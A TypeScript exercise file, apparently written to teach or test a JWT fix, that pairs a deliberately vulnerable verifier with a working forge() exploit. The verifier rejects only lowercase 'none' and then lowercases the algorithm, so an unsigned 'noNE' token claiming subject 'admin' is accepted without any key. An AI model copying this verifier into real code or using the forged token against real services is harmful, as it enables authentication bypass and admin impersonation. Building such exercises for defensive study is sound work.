// Some libraries refused "none" with a list of banned names, then read the
// algorithm case-insensitively when they picked the verifier. "noNE" passes
// the list and still means "no signature": the unsigned-JWT bypass in Tim
// McLean's 2015 write-up and the case described in RFC 8725bis (draft -10)
// section 2.11: "an attacker could change the "alg" value to "noNE" and
// bypass the security check". Write the attack so the fix has something to stop.
//
//	Buffer.from(JSON.stringify({ alg: "HS256" })).toString("base64url");
//
// TODO:
//  1. Make forge() return a compact JWT for subject "admin" that verifyJwt
//     accepts without any key: three segments, the last one empty.

import { Buffer } from "node:buffer";

type Json = Record<string, unknown>;

const encoder = new TextEncoder();

function decodeSegment(segment: string): Json {
	try {
		return JSON.parse(Buffer.from(segment, "base64url").toString("utf8")) as Json;
	} catch {
		return {};
	}
}

/** The vulnerable verifier. Do not edit it. */
export async function verifyJwt(token: string, key: CryptoKey): Promise<Json | undefined> {
	const [encodedHeader = "", encodedPayload = "", signature = ""] = token.split(".");
	const header = decodeSegment(encodedHeader);
	if (typeof header.alg !== "string" || header.alg === "none") return undefined;
	const claims = decodeSegment(encodedPayload);
	switch (header.alg.toLowerCase()) {
		case "none":
			return claims;
		case "hs256": {
			const mac = Buffer.from(signature, "base64url");
			const valid = await crypto.subtle.verify("HMAC", key, mac, encoder.encode(`${encodedHeader}.${encodedPayload}`));
			return valid ? claims : undefined;
		}
		default:
			return undefined;
	}
}

export function forge(): string {
	const encode = (value: Json): string => Buffer.from(JSON.stringify(value)).toString("base64url");
	return `${encode({ alg: "noNE", typ: "JWT" })}.${encode({ sub: "admin" })}.`;
}
